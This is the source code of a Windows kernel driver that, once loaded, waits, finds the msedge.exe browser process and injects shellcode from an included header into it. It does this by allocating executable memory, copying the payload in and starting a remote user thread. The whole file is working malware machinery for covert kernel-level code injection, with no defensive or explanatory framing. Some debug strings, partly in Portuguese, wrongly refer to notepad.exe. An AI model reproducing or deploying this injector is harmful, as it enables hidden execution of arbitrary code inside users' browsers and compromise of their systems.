#pragma warning(disable: 4996)

#include <ntddk.h>

#include <wdm.h>

#include "shellcode.h"

#pragma comment(lib, "ntoskrnl.lib")




#define PROCESS_VM_OPERATION 0x0008

#define PROCESS_VM_WRITE 0x0020

#define PROCESS_CREATE_THREAD 0x0002



extern "C" {

    NTSYSAPI NTSTATUS NTAPI ZwAllocateVirtualMemory(

        HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,

        PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect);



    NTSYSAPI NTSTATUS NTAPI ZwFreeVirtualMemory(

        HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG FreeType);



    NTSYSAPI NTSTATUS NTAPI ZwQuerySystemInformation(

        ULONG SystemInformationClass, PVOID SystemInformation,

        ULONG SystemInformationLength, PULONG ReturnLength);



    NTSYSAPI NTSTATUS NTAPI ZwOpenProcess(

        PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,

        POBJECT_ATTRIBUTES ObjectAttributes, PCLIENT_ID ClientId);



    NTKERNELAPI NTSTATUS NTAPI MmCopyVirtualMemory(

        PEPROCESS SourceProcess, PVOID SourceAddress, PEPROCESS TargetProcess,

        PVOID TargetAddress, SIZE_T BufferSize, KPROCESSOR_MODE PreviousMode,

        PSIZE_T ReturnSize);



    NTKERNELAPI NTSTATUS NTAPI ObReferenceObjectByHandle(

        HANDLE Handle, ACCESS_MASK DesiredAccess, POBJECT_TYPE ObjectType,

        KPROCESSOR_MODE AccessMode, PVOID* Object, POBJECT_HANDLE_INFORMATION HandleInformation);



    extern POBJECT_TYPE* PsProcessType;



    typedef NTSTATUS(NTAPI* PUSER_THREAD_START_ROUTINE)(PVOID ThreadParameter);



    NTSYSAPI NTSTATUS NTAPI RtlCreateUserThread(

        HANDLE ProcessHandle, PSECURITY_DESCRIPTOR SecurityDescriptor, BOOLEAN CreateSuspended,

        ULONG StackZeroBits, SIZE_T StackReserve, SIZE_T StackCommit,

        PUSER_THREAD_START_ROUTINE StartAddress, PVOID Parameter, PHANDLE ThreadHandle, PCLIENT_ID ClientId);

}



typedef struct _SYSTEM_PROCESS_INFORMATION {

    ULONG NextEntryOffset;

    ULONG NumberOfThreads;

    LARGE_INTEGER WorkingSetPrivateSize;

    ULONG HardFaultCount;

    ULONG NumberOfThreadsHighWatermark;

    ULONGLONG CycleTime;

    LARGE_INTEGER CreateTime;

    LARGE_INTEGER UserTime;

    LARGE_INTEGER KernelTime;

    UNICODE_STRING ImageName;

    KPRIORITY BasePriority;

    HANDLE UniqueProcessId;

    HANDLE InheritedFromUniqueProcessId;

    ULONG HandleCount;

    ULONG SessionId;

    ULONG_PTR UniqueProcessKey;

    SIZE_T PeakVirtualSize;

    SIZE_T VirtualSize;

    ULONG PageFaultCount;

    SIZE_T PeakWorkingSetSize;

    SIZE_T WorkingSetSize;

    SIZE_T QuotaPeakPagedPoolUsage;

    SIZE_T QuotaPagedPoolUsage;

    SIZE_T QuotaPeakNonPagedPoolUsage;

    SIZE_T QuotaNonPagedPoolUsage;

    SIZE_T PagefileUsage;

    SIZE_T PeakPagefileUsage;

    SIZE_T PrivatePageCount;

    LARGE_INTEGER ReadOperationCount;

    LARGE_INTEGER WriteOperationCount;

    LARGE_INTEGER OtherOperationCount;

    LARGE_INTEGER ReadTransferCount;

    LARGE_INTEGER WriteTransferCount;

    LARGE_INTEGER OtherTransferCount;

} SYSTEM_PROCESS_INFORMATION, * PSYSTEM_PROCESS_INFORMATION;




volatile BOOLEAN g_ShouldStop = FALSE;



extern "C" {



    NTSTATUS FindProcessIdByName(PCWSTR processName, PHANDLE pidOut) {

        NTSTATUS status;

        ULONG bufferSize = 0;

        PVOID buffer = NULL;

        UNICODE_STRING targetProcessName;



        if (!processName || !pidOut) {

            return STATUS_INVALID_PARAMETER;

        }

        RtlInitUnicodeString(&targetProcessName, processName);




        status = ZwQuerySystemInformation(5, NULL, 0, &bufferSize);

        if (bufferSize == 0) {

            return STATUS_INSUFFICIENT_RESOURCES;

        }


        buffer = ExAllocatePoolWithTag(NonPagedPool, bufferSize, 'CORP');

        if (!buffer) {

            DbgPrint("[FIND] Failed to allocate memory for process list\n");

            return STATUS_INSUFFICIENT_RESOURCES;

        }


        RtlZeroMemory(buffer, bufferSize);



        status = ZwQuerySystemInformation(5, buffer, bufferSize, &bufferSize);

        if (!NT_SUCCESS(status)) {

            DbgPrint("[FIND] ZwQuerySystemInformation failed: 0x%X\n", status);

            ExFreePoolWithTag(buffer, 'CORP');

            return status;

        }



        __try {

            PSYSTEM_PROCESS_INFORMATION processInfo = (PSYSTEM_PROCESS_INFORMATION)buffer;

            while (TRUE) {

                if (processInfo->ImageName.Buffer != NULL &&

                    processInfo->ImageName.Length > 0) {



                    if (RtlCompareUnicodeString(&processInfo->ImageName, &targetProcessName, TRUE) == 0) {

                        *pidOut = processInfo->UniqueProcessId;

                        ExFreePoolWithTag(buffer, 'CORP');

                        return STATUS_SUCCESS;

                    }

                }



                if (processInfo->NextEntryOffset == 0) {

                    break;

                }

                processInfo = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)processInfo + processInfo->NextEntryOffset);

            }

        }

        __except (EXCEPTION_EXECUTE_HANDLER) {

            DbgPrint("[FIND] Exception while parsing process list\n");

            ExFreePoolWithTag(buffer, 'CORP');

            return STATUS_UNSUCCESSFUL;

        }



        ExFreePoolWithTag(buffer, 'CORP');

        return STATUS_NOT_FOUND;

    }



    NTSTATUS InjectShellcode(HANDLE targetPid, PVOID shellcode, SIZE_T shellcodeSize) {

        NTSTATUS status;

        HANDLE hProcess = NULL;

        HANDLE hThread = NULL;

        PVOID remoteBuffer = NULL;

        OBJECT_ATTRIBUTES objAttr;

        CLIENT_ID clientId;

        PEPROCESS targetProcess = NULL;

        SIZE_T bytesWritten = 0;

        SIZE_T allocSize = 0;



        if (!shellcode || shellcodeSize == 0) {

            return STATUS_INVALID_PARAMETER;

        }


        if (targetPid == NULL || targetPid == (HANDLE)-1) {

            DbgPrint("[INJECT] Invalid PID\n");

            return STATUS_INVALID_PARAMETER;

        }



        __try {

            InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

            clientId.UniqueProcess = targetPid;

            clientId.UniqueThread = NULL;



            status = ZwOpenProcess(&hProcess, PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD,

                &objAttr, &clientId);

            if (!NT_SUCCESS(status)) {

                DbgPrint("[INJECT] Failed to open process. Status: 0x%X\n", status);

                return status;

            }



            allocSize = shellcodeSize;

            status = ZwAllocateVirtualMemory(hProcess, &remoteBuffer, 0, &allocSize,

                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

            if (!NT_SUCCESS(status)) {

                DbgPrint("[INJECT] Failed to allocate memory. Status: 0x%X\n", status);

                ZwClose(hProcess);

                return status;

            }



            if (!remoteBuffer) {

                DbgPrint("[INJECT] Remote buffer is NULL after allocation\n");

                ZwClose(hProcess);

                return STATUS_INSUFFICIENT_RESOURCES;

            }



            status = ObReferenceObjectByHandle(hProcess, PROCESS_VM_WRITE, *PsProcessType,

                KernelMode, (PVOID*)&targetProcess, NULL);

            if (!NT_SUCCESS(status)) {

                DbgPrint("[INJECT] Failed to get PEPROCESS. Status: 0x%X\n", status);

                SIZE_T regionSize = 0;

                ZwFreeVirtualMemory(hProcess, &remoteBuffer, &regionSize, MEM_RELEASE);

                ZwClose(hProcess);

                return status;

            }


            if (!targetProcess) {

                DbgPrint("[INJECT] Target process object is NULL\n");

                SIZE_T regionSize = 0;

                ZwFreeVirtualMemory(hProcess, &remoteBuffer, &regionSize, MEM_RELEASE);

                ZwClose(hProcess);

                return STATUS_UNSUCCESSFUL;

            }



            status = MmCopyVirtualMemory(PsGetCurrentProcess(), shellcode, targetProcess,

                remoteBuffer, shellcodeSize, KernelMode, &bytesWritten);


            ObDereferenceObject(targetProcess);

            targetProcess = NULL;



            if (!NT_SUCCESS(status)) {

                DbgPrint("[INJECT] Failed to copy memory. Status: 0x%X, Bytes written: %zu\n",

                    status, bytesWritten);

                SIZE_T regionSize = 0;

                ZwFreeVirtualMemory(hProcess, &remoteBuffer, &regionSize, MEM_RELEASE);

                ZwClose(hProcess);

                return status;

            }



            if (bytesWritten != shellcodeSize) {

                DbgPrint("[INJECT] Partial write: %zu of %zu bytes\n", bytesWritten, shellcodeSize);

            }


            LARGE_INTEGER shortDelay;

            shortDelay.QuadPart = -1000000LL; 

            KeDelayExecutionThread(KernelMode, FALSE, &shortDelay);



            status = RtlCreateUserThread(hProcess, NULL, FALSE, 0, 0, 0,

                (PUSER_THREAD_START_ROUTINE)remoteBuffer, NULL, &hThread, NULL);

            if (!NT_SUCCESS(status)) {

                DbgPrint("[INJECT] Failed to create remote thread. Status: 0x%X\n", status);

                SIZE_T regionSize = 0;

                ZwFreeVirtualMemory(hProcess, &remoteBuffer, &regionSize, MEM_RELEASE);

                ZwClose(hProcess);

                return status;

            }

            shortDelay.QuadPart = -5000000LL;

            KeDelayExecutionThread(KernelMode, FALSE, &shortDelay);



            if (hThread) {

                ZwClose(hThread);

            }

            ZwClose(hProcess);



            DbgPrint("[INJECT] Injection completed successfully\n");

            return STATUS_SUCCESS;

        }

        __except (EXCEPTION_EXECUTE_HANDLER) {

            DbgPrint("[INJECT] Exception occurred during injection\n");


            if (targetProcess) {

                ObDereferenceObject(targetProcess);

            }

            if (remoteBuffer && hProcess) {

                SIZE_T regionSize = 0;

                ZwFreeVirtualMemory(hProcess, &remoteBuffer, &regionSize, MEM_RELEASE);

            }

            if (hThread) {

                ZwClose(hThread);

            }

            if (hProcess) {

                ZwClose(hProcess);

            }

            return STATUS_UNSUCCESSFUL;

        }

    }



    VOID InjectionThread(PVOID StartContext) {
        UNREFERENCED_PARAMETER(StartContext);

        LARGE_INTEGER initialDelay;
        initialDelay.QuadPart = -30 * 10000000LL; 
        KeDelayExecutionThread(KernelMode, FALSE, &initialDelay);


        HANDLE targetPid = NULL;
        ULONG attemptCount = 0;
        const ULONG MAX_ATTEMPTS = 60;

        while (!g_ShouldStop && attemptCount < MAX_ATTEMPTS) {
            attemptCount++;

            NTSTATUS findStatus = FindProcessIdByName(L"msedge.exe", &targetPid);
            if (NT_SUCCESS(findStatus) && targetPid != NULL) {
                DbgPrint("[THREAD] notepad.exe encontrado! PID: %p\n", targetPid);

                NTSTATUS injectionStatus = InjectShellcode(targetPid, g_Shellcode, g_ShellcodeSize);

                if (NT_SUCCESS(injectionStatus)) {
                    DbgPrint("[THREAD][SUCESSO] Injecao completada!\n");
                }
                else {
                    DbgPrint("[THREAD][FALHA] Injecao falhou com status: 0x%X\n", injectionStatus);
                }
                break; 
            }

            if (g_ShouldStop) {
                break;
            }

            LARGE_INTEGER delay;
            delay.QuadPart = -5 * 10000000LL;
            KeDelayExecutionThread(KernelMode, FALSE, &delay);
        }

        PsTerminateSystemThread(STATUS_SUCCESS);
    }


    VOID DriverUnload(PDRIVER_OBJECT DriverObject) {

        UNREFERENCED_PARAMETER(DriverObject);



        g_ShouldStop = TRUE;




        LARGE_INTEGER delay;

        delay.QuadPart = -2 * 10000000LL;

        KeDelayExecutionThread(KernelMode, FALSE, &delay);



        DbgPrint("[DRIVER] Driver is being unloaded.\n");

    }



    NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {

        UNREFERENCED_PARAMETER(RegistryPath);

        DbgPrint("[DRIVER] DriverEntry called.\n");



        DriverObject->DriverUnload = DriverUnload;



        g_ShouldStop = FALSE;



        HANDLE threadHandle = NULL;

        NTSTATUS status = PsCreateSystemThread(

            &threadHandle,

            (ACCESS_MASK)0,

            NULL,

            NULL,

            NULL,

            InjectionThread,

            NULL

        );



        if (NT_SUCCESS(status)) {

            DbgPrint("[DRIVER] Injection thread created successfully.\n");

            ZwClose(threadHandle);

        }

        else {

            DbgPrint("[DRIVER][ERROR] Failed to create injection thread. Status: 0x%X\n", status);

            return status;

        }




        return STATUS_SUCCESS;

    }

}